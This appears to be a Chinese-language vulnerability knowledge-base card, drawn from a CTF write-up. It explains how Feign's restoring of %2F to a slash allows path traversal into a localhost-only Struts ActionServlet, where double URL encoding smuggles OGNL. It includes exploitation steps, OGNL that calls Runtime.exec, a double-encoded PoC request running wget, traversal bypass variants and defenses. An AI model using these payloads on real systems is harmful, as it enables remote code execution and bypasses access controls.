---
id: web-java-framework-feign-path-param-encoded-slash-traversal-double-decode-ognl
title: Feign 路径参数编码差异：%2F 被还原为 / 造成 ../ 穿越，二次 URL 编码借后端 ActionServlet 二次解码注入 OGNL
type: scenario
domain: web
path: web/java/framework
technique: feign-path-param-encoded-slash-traversal-double-decode-ognl
aliases:
- Feign 路径穿越
- 编码斜杠 %2F 被还原为 /
- 双写编码绕过 Feign
- ActionServlet 二次解码 OGNL
- 内网 IPCheckFilter 绕过
- the path to shell
tags:
- java
- feign
- spring-cloud
- path-traversal
- double-encoding
- ognl
- struts
- ssrf
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:27:55+08:00'
  notes: 已对照原文 the path to shell 核对：app.war UserController 将 name 拼入 Feign 路径、Feign 把 %2F 还原为 / 而其他字符仍编码、ActionServlet 对路径二次解码、IPCheckFilter 仅本机访问，均与原文一致；卡内 PoC URL 与原文逐字一致，OGNL 表达式与原文相同；原文未标记版本。PoC 未独立执行
---

## 一句话结论

Spring Cloud Feign 客户端把请求参数拼进目标路径时会做 URL 编码，但它会把 `%2F` 再还原为 `/`，攻击者用 `..%2F..%2F` 即可从 `app.war` 的 `/user/<name>` 路径穿越到同机 `backend.war` 的 `/action/...`；由于 `?`、`$` 等其余特殊字符仍会被编码，对 OGNL payload 做二次 URL 编码（`%2528` 等），后端 Struts `ActionServlet` 对路径参数再解码一次，即可在受 `IPCheckFilter` 保护、仅允许本机访问的 ActionServlet 上执行 OGNL 表达式。

## 原理

- **架构**：`backend.war` 的 `ActionServlet` 接受 URL 路径中的 OGNL 表达式，但整个应用被 `IPCheckFilter` 限制为仅本机访问；`app.war` 的 `UserController` 把用户参数 `name` 直接拼进 Feign client 的请求路径，由 app 主机（localhost）向 backend 发起请求。
- **Feign 的编码行为**：Feign 默认对路径参数做 URL 编码，绝大多数特殊字符会被编码成 `%XX`，看似阻止了路径穿越；但 `%2F` 在编码后会被还原成 `/`，因此 `name = ..%2F..%2F..%2Fbackend%2Faction%2F...` 可以向上跳出 app 的 `/user/` 路由，访问到同主机 backend 的 ActionServlet。
- **二次解码**：`?`、`$`、括号等字符仍被 Feign 编码，直接用会被后端当成普通字符；但 ActionServlet 对路径参数做了二次 URL 解码，所以攻击者把整个 OGNL 表达式先 URL 编码一次、再把 `%` 编码成 `%25`（即双重编码），Feign 保持 `%25xx` 传给后端，后端第一次解码得到 `%xx` 形式的 OGNL，第二次解码还原为真正的表达式。
- **OGNL 执行**：ActionServlet 将路径片段拼进 OGNL 求值，表达式可实例化 `javax.script.ScriptEngineManager` 并 `eval` JavaScript，或直接调用 `Runtime.exec`，从而在 backend 主机执行命令——同时绕过了 IPCheckFilter（请求源是 app 主机的 localhost）。
- **根因**：路径参数在“客户端编码 → 服务端解码 → 后端框架再解码”链路上缺乏统一的规范化与白名单；Feign 对 `%2F` 的特殊处理使编码不等于安全。

## 触发条件

- 应用使用 Feign 客户端把用户输入拼进请求路径（而非 query/body），且后端存在受内网/本机限制的敏感路由。
- 目标后端对路径参数做二次 URL 解码（Struts ActionServlet 等），并把解码结果交给 OGNL/表达式引擎。
- 攻击者能访问前端 `app.war` 的入口（`/user/<name>`），且该请求由 app 主机发起（可命中 localhost 限制）。
- Feign/框架版本表现出 `%2F` 还原为 `/` 的行为；路径穿越目标路由可猜测或从源码/报错获得。

## 利用步骤

1. 审计前端控制器，确认 `name` 被拼进 Feign 路径且目标服务地址为同机/内网 backend；确认 backend 的 ActionServlet 路由与 IP 限制。
2. 先用 `..%2F..%2F` 测试能否穿越到 backend 的普通路由（响应差异/报错确认命中）。
3. 构造 OGNL 表达式（如 `((new javax.script.ScriptEngineManager()).getEngineByName('js')).eval('java.lang.Runtime.getRuntime().exec("...")')`），对表达式整体做两次 URL 编码（`%` → `%25`），再作为 `name` 发送。
4. 观察 Feign 编码后的实际请求路径与 backend 解码结果，微调编码层数/顺序，直到 ActionServlet 执行表达式。
5. 用 `touch`/DNS 外带/回显验证命令执行；随后按需反弹 shell 或读取 flag。

## PoC

```http
GET /app/user/..%252F..%252F..%252Fbackend%252Faction%252F%2528%2528%256E%2565%2577%2520%256A%2561%2576%2561%2578%252E%2573%2563%2572%2569%2570%2574%252E%2553%2563%2572%2569%2570%2574%2545%256E%2567%2569%256E%2565%254D%2561%256E%2561%2567%2565%2572%2528%2529%2529%252E%2567%2565%2574%2545%256E%2567%2569%256E%2565%2542%2579%254E%2561%256D%2565%2528%2527%256A%2573%2527%2529%2529%252E%2565%2576%2561%256C%2528%2527%256A%2561%2576%2561%252E%256C%2561%256E%2567%252E%2552%2575%256E%2574%2569%256D%2565%252E%2567%2565%2574%2552%2575%256E%2574%2569%256D%2565%2528%2529%252E%2565%2578%2565%2563%2528%2522%2577%2567%2565%2574%2520%256C%256F%2563%2561%256C%2568%256F%2573%2574%253A%2531%2532%2533%2534%2522%2529%2527%2529 HTTP/1.1
Host: target
```

解码后的路径前缀为 `/app/user/..%2F..%2F..%2Fbackend%2Faction%2F`，其后是双重编码的 OGNL 表达式。

说明：结构复现的通用 payload，路由、编码层数与表达式按目标源码调整；不访问、不执行。

## 变体与关联

- 变体：Feign 之外，任何“客户端编码 + 服务端二次解码”的 HTTP 客户端/网关组合都可能出现同类差异（RestTemplate、OkHttp 拦截器、Nginx `merge_slashes` 等）。
- 变体：若 `%2F` 被严格拒绝，可尝试 `..;`、`%5c`（Windows）、全角斜杠或路径参数注入点换到 header/query。
- 变体：后端二次解码处的 sink 换成 SpEL/MVEL/模板注入或文件包含，同样可用双重编码投递。
- 关联：[[web-generic-file-inclusion-double-encoded-alternating-dotdot-traversal]]（双重编码路径穿越的通用手法）；[[web-java-framework-spring-config-double-decode-backslash-traversal-heapdump]]（Spring 配置双重解码穿越）；[[web-java-expression-ognl-high-version-reflection-invoke-bypass]]（OGNL 注入在高版本下的反射执行方式）。
- 边界：Feign 版本不再还原 `%2F`、后端只解码一次、路径路由做规范化/白名单、backend 不可从 app 主机访问时失效。

## 检测与防御

- **路径处理**：不要用字符串拼接构造 Feign 路径；对用户参数做严格白名单（如仅 `[a-zA-Z0-9_-]`），禁止 `%`、`.`、`/`、`\`；路由层对规范化后的路径做权限校验。
- **解码一致性**：客户端与服务端/框架使用同一套解码与规范化规则，拒绝多重编码；对解码后仍含 `%` 的路径直接拒绝。
- **访问控制**：IPCheckFilter 之类限制不能替代认证授权；backend 敏感路由加独立认证，不信任来自前端的任意路径。
- **检测**：请求路径含 `%25`、`..%2F`、双重编码的 OGNL/表达式特征；app 主机对 backend 的异常路径访问与命令执行告警。
